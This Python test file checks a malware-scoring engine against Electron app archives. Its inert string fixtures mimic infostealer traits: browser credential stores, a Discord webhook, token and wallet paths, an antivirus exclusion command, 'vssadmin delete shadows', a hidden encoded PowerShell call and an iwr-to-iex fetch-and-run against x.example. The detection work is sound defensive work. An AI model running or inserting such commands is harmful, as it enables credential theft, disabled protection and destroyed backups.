# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The code of Electron apps (resources\\app.asar, resources\\app): what the app does is there, not in its .exe.

Every fixture is text that nothing runs. The telling words are put together from pieces, so that no antivirus takes
this file for the thing it describes."""
import json, os, random, shutil, struct, time, unittest, zipfile
from unittest import mock

from tests import _env
import engine as E
import gatekeeper as GK
import protect as P
from tests.test_fp_fixes import ELECTRON, engine_program

EXE = engine_program(ELECTRON)
STORES = "const a = path.join(base, 'Login " + "Data'); const b = path.join(base, 'Local " + "State');"
HOOK = "const u = 'https://discord" + ".com/api/web" + "hooks/123/abc';"
TOKENS = "const m = /dQw4w9Wg" + "XcQ:[^\"]*/;"
WALLETS = r"const w = [home + '\\Exo" + r"dus\\exodus.wal" + r"let', 'wal" + "let.dat'];"
NO_AV = "spawn('powershell', ['-Command', 'Add-Mp" + "Preference', '-Exclusion" + "Path', dir]);"
NO_BACKUP = "spawn('vss" + "admin', ['delete', 'sha" + "dows', '/all']);"
HIDDEN = "exec('powershell -w hid" + "den -enc " + 'SQBFAFgAIAAo' * 6 + "');"
FETCH_RUN = "exec(`powershell -c \"iw" + "r https://x.example/a | ie" + "x\"`);"
SCRAMBLED = ' '.join(f'var _0x{i % 40 + 4096:x}=_0x{i % 37 + 8192:x};' for i in range(200))
HARMLESS = ("// login data and local state are kept by React; PowerShell users: see iwr, iex\n"
            "const modes = /\\b(powershell|iwr|iex|invoke-webrequest|invoke-expression|vssadmin|bcdedit)\\b/;\n"
            "autoUpdater.checkForUpdates(); shell.openExternal('https://discord.com/invite/abc');\n")


def asar(files, header=None):
    """A real Electron archive with these files ({'dir/name': bytes})."""
    body, root = b'', {'files': {}}
    for name, data in files.items():
        data = data.encode() if isinstance(data, str) else data
        node = root
        *dirs, last = name.split('/')
        for d in dirs:
            node = node['files'].setdefault(d, {'files': {}})
        node['files'][last] = {'size': len(data), 'offset': str(len(body))}
        body += data
    js = json.dumps(root).encode() if header is None else header
    pad = -len(js) % 4
    return struct.pack('<4I', 4, 8 + len(js) + pad, 4 + len(js) + pad, len(js)) + js + b'\0' * pad + body


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = _env.work_dir('electron')
        shutil.rmtree(self.dir, ignore_errors=True)
        os.makedirs(self.dir)
        p = mock.patch.object(E, 'ELECTRON_MIN', 0)
        p.start()
        self.addCleanup(p.stop)

    def write(self, rel, data):
        p = os.path.join(self.dir, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, 'wb') as f:
            f.write(data.encode() if isinstance(data, str) else data)
        return p

    def app(self, code=None, where=r'resources\app.asar'):
        """An Electron program with this code next to it, rated."""
        exe = self.write('App.exe', EXE)
        if code is not None:
            self.write(where, asar({'package.json': '{"main": "main.js"}', 'main.js': code}) if where.endswith('.asar') else code)
        return self.rate(exe)

    def rate(self, path):
        r = E.analyze_file(path)
        self.assertFalse(r['error'], r['error'])
        E.finalize(r)
        return r

    def rate_asar(self, data):
        return self.rate(self.write('x.asar', data))


class Signs(Base):
    def test_a_harmless_app_is_rated_as_before(self):
        bare, app = self.app(), self.app(HARMLESS)
        self.assertEqual((app['score'], app['app_code']), (bare['score'] - 8, 0), app['reasons'])   # 8: no code found
        self.assertIn('app.asar', app['details']['app code'])
        self.assertIn('none found', bare['details']['app code'])

    def test_an_app_that_steals_and_sends_is_high(self):
        for where in (r'resources\app.asar', r'resources\app\main.js', r'resources\app.asar.unpacked\lib\x.js',
                      r'5333c1dd67\resources\app\main.js'):
            with self.subTest(where):
                self.setUp()
                r = self.app(STORES + HOOK, where)
                self.assertEqual(r['app_code'], 47, r['reasons'])
                self.assertIn(r['level'], ('high', 'critical'))
        r = self.rate_asar(asar({'main.js': STORES + HOOK}))         # and the archive on its own
        self.assertEqual((r['kind'], r['level']), ('asar', 'high'), r['reasons'])

    def test_each_sign(self):
        for code, pts, text in ((STORES, 12, 'passwords or cookies saved in browsers'), (TOKENS, 12, 'Discord or Telegram logins'),
                                (WALLETS, 12, 'crypto wallets'), (HOOK, 10, 'webhook address'),
                                (NO_AV, 25, 'blind antivirus'), (NO_BACKUP, 35, 'deletes backups'),
                                (HIDDEN, 20, 'hidden with an encoded command'), (FETCH_RUN, 20, 'download something'),
                                (SCRAMBLED, 10, 'scrambled on purpose'),
                                (STORES + TOKENS + WALLETS, 36, 'crypto wallets')):
            with self.subTest(text):
                r = self.app(code)
                self.assertEqual(r['app_code'], pts, r['reasons'])
                self.assertTrue(any(text in t and h for _, t, h in r['reasons']), r['reasons'])

    def test_one_weak_sign_alone_does_not_make_an_unsigned_app_high(self):
        # 32 points is what an unsigned Electron app has without any (see 2026-12-22.3)
        for code in (STORES, TOKENS, WALLETS, HOOK, SCRAMBLED):
            self.assertLess(32 + self.app(code)['app_code'], 45)

    def test_words_spelled_in_character_codes(self):
        spell = lambda s, f: "x('" + ''.join(f % ord(c) for c in s) + "')"
        for f in ('\\x%02x', '\\u%04x'):
            r = self.app(spell('Login ' + 'Data', f).replace("x('", "x('/") + spell('/Local ' + 'State', f) + HOOK)
            self.assertEqual(r['app_code'], 47, (f, r['reasons']))

    def test_compiled_code_is_reported(self):
        for name in ('resources/app.asar', 'resources/app/main.jsc'):
            self.setUp()
            self.write(name, asar({'main.jsc': b'\1' * 4000}) if name.endswith('.asar') else b'\1' * 4000)
            r = self.rate(self.write('App.exe', EXE))
            self.assertTrue(r['incomplete'])
            self.assertTrue(any('compiled ("main.jsc")' in t for _, t, _ in r['reasons']), r['reasons'])

    def test_a_known_malware_marker(self):
        with mock.patch.dict(E.IOCS, {'strings': {'marker-of-test-malware'}}):
            self.assertEqual(self.app('connect("Marker-Of-Test-Malware")')['app_code'], 45)

    def test_a_sign_on_the_border_of_two_pieces(self):
        with mock.patch.object(E, 'APP_PIECE', 5000):
            for pad in range(4600, 5000, 37):
                r = self.rate_asar(asar({'main.js': ' ' * pad + STORES + HOOK}))
                self.assertEqual(r['app_code'], 47, pad)

    def test_other_programs_are_not_looked_at(self):
        self.write(r'resources\app.asar', asar({'main.js': STORES + HOOK}))
        r = self.rate(self.write('App.exe', engine_program(ELECTRON[:900])))     # not an Electron program
        self.assertNotIn('app_code', r)


class TheProgramDoesNotVouchForItsCode(Base):
    def test_a_signature_or_known_fingerprint_takes_nothing_off(self):
        r = self.app(STORES + HOOK)
        r.update(signed_valid=True, trusted_signer=True)
        E.add(r, -25, 'digitally signed by Somebody')
        E.add(r, -15, 'known file (CIRCL hashlookup: x)')
        E.finalize(r)
        self.assertGreaterEqual(r['score'], 47)
        self.assertEqual(r['level'], 'high')

    def test_the_memory_of_clean_programs(self):
        exe, box = self.write('App.exe', EXE), self.write(r'resources\app.asar', asar({'main.js': HARMLESS}))

        def remember():
            st = os.stat(exe)
            key = E._cache_key(st, exe)
            r = E.analyze_file(exe)
            r['reasons'] = []                       # as if signed by a known company: Low
            E.finalize(r)
            E.remember_clean(r, st, 'gen', key)
        remember()
        self.assertIsNotNone(E.clean_result_cached(exe, 'gen')[0])
        self.write(r'resources\app.asar', asar({'main.js': HARMLESS.replace('React', 'Preact'[:5])}))   # same size
        self.assertIsNone(E.clean_result_cached(exe, 'gen')[0])
        remember()
        self.assertIsNotNone(E.clean_result_cached(exe, 'gen')[0])
        self.write(r'resources\app\index.js', 'x')                                   # Electron takes this one instead
        self.assertIsNone(E.clean_result_cached(exe, 'gen')[0])
        with mock.patch.object(E, 'APP_KEYS', 1):                                    # too many files to keep track of
            remember()
            self.assertIsNone(E.clean_result_cached(exe, 'gen')[0])
        os.remove(box)

    def test_a_started_program_is_new_when_its_code_changed(self):
        exe = self.write('App.exe', EXE)
        for what in (GK._pkey, P.program_key):
            for rel in (r'resources\app.asar', r'resources\app\package.json', r'resources\app\lib\main.js'):
                before = what(exe)
                self.assertEqual(before, what(exe))
                self.write(rel, '{"main": "lib/main"}' if rel.endswith('json') else os.urandom(20))
                self.assertNotEqual(before, what(exe), rel)
            shutil.rmtree(os.path.join(self.dir, 'resources'))

    def test_an_allowed_program_with_other_code_is_not_allowed(self):
        def rated(code):
            r = self.app(code)
            E.apply_allow(r)
            return r
        r = rated(HARMLESS)
        self.assertEqual(E.allow_id(r), r['sha256'])
        ids = [E.allow_add('file', os.path.join(self.dir, 'App.exe'), r['sha256'])['id']]
        try:
            self.assertTrue(rated(HARMLESS).get('allowed'))
            self.assertTrue(rated(HARMLESS + ' ').get('allowed'))        # an update of a harmless app asks nothing
            bad = rated(STORES + HOOK)                                   # the same program file, other code
            self.assertFalse(bad.get('allowed'))
            self.assertEqual(len(E.allow_id(bad)), 64)
            ids.append(E.allow_add('file', os.path.join(self.dir, 'App.exe'), E.allow_id(bad))['id'])
            self.assertTrue(rated(STORES + HOOK).get('allowed'))
            self.assertFalse(rated(STORES + HOOK + WALLETS).get('allowed'))
        finally:
            for x in ids:
                E.allow_remove(x)


class Archives(Base):
    def test_programs_and_scripts_inside(self):
        dev = 'Invoke-WebRequest https://x.example/a.msi -OutFile a.msi\nStart-Process msiexec.exe a.msi\n'
        r = self.rate_asar(asar({f'node_modules/t/bin/{i}.ps1': dev for i in range(3)}))
        self.assertEqual([m['score'] >= 20 for m in r['members']], [True] * 3)
        self.assertLess(r['score'], 20, r['reasons'])                    # VS Code's own archive was Medium for these
        bad = 'vssadmin delete sha' + 'dows /all\nAdd-Mp' + 'Preference -Exclusion' + 'Path C:\\\n'
        r = self.rate_asar(asar({'tools/x.ps1': bad}))
        self.assertGreaterEqual(r['score'], 45, r['reasons'])
        r = self.rate_asar(asar({'photo.jpg': EXE}))
        self.assertTrue(any('disguised as a .jpg' in w for m in r['members'] for w in m['why']), r['members'])

    def test_inside_a_zip(self):
        p = os.path.join(self.dir, 'app.zip')
        with zipfile.ZipFile(p, 'w') as z:
            z.writestr('App/resources/app.asar', asar({'main.js': STORES + HOOK}))
        r = self.rate(p)
        self.assertEqual(r['members'][0]['level'], 'high', r['members'])
        self.assertGreaterEqual(r['score'], 20)

    def test_one_inside_the_other(self):
        data = asar({'main.js': 'x'})
        for _ in range(12):
            data = asar({'inner.asar': data + b' ' * 64})
        self.assertTrue(self.rate_asar(data)['kind'] == 'asar')

    def test_damaged_and_hostile_archives(self):
        good = asar({'main.js': STORES + HOOK, 'a/b.ps1': 'x' * 100})
        deep = b'{"files":' + b'{"a":{"files":' * 100000
        bad = {'not a list': asar({}, b'{"files": 3}'), 'no files': asar({}, b'{"x": {}}'), 'a list': asar({}, b'{"files": []}'),
               'deep': asar({}, deep), 'cut': good[:60], 'not text': asar({}, b'{\xff\xfe\0'),
               'negative': asar({}, b'{"files": {"a.exe": {"offset": "-900", "size": 90}}}'),
               'text size': asar({}, b'{"files": {"a.exe": {"offset": "x", "size": 90}}}'),
               'too long': struct.pack('<4I', 4, 0xFFFFFFF0, 0xFFFFFFEC, 0xFFFFFFE0) + good[16:]}
        for what, data in bad.items():
            with self.subTest(what):
                r = self.rate_asar(data)
                self.assertTrue(r['incomplete'], r['reasons'])
        r = self.rate_asar(asar({}, b'{"files": {"a.exe": {"offset": "0", "size": 99999999999999}}}'))
        self.assertTrue(r['incomplete'])
        # the code is searched whatever the list says
        r = self.rate_asar(asar({'main.js': STORES + HOOK}).replace(b'"files"', b'"filez"'))
        self.assertEqual(r['app_code'], 47)

    def test_random_damage(self):
        rnd, good = random.Random(7), asar({'main.js': STORES + HOOK, 'a/b.ps1': 'x' * 100, 'c.node': EXE[:3000]})
        for _ in range(150):
            data = bytearray(good)
            for _ in range(rnd.randint(1, 6)):
                data[rnd.randrange(300)] = rnd.randrange(256)
            r = E.new_result('x.asar')
            E.analyze_asar(r, bytes(data), len(data), E.new_ctx(), 0)       # raises nothing

    def test_padding_cannot_hide_or_stall(self):
        t = time.time()
        r = self.rate_asar(asar({'pad.js': 'powershell -x "a" | b;\n' * 600000, 'main.js': STORES + HOOK}))
        self.assertEqual(r['app_code'], 47)
        self.assertTrue(r['incomplete'])                                    # says that not every command was checked
        self.assertLess(time.time() - t, 40)

    def test_the_time_limit(self):
        r = E.new_result('x.asar')
        E.analyze_asar(r, asar({'main.js': STORES}), 10, E.new_ctx(seconds=-1), 0)
        self.assertTrue(r['incomplete'])


if __name__ == '__main__':
    unittest.main()
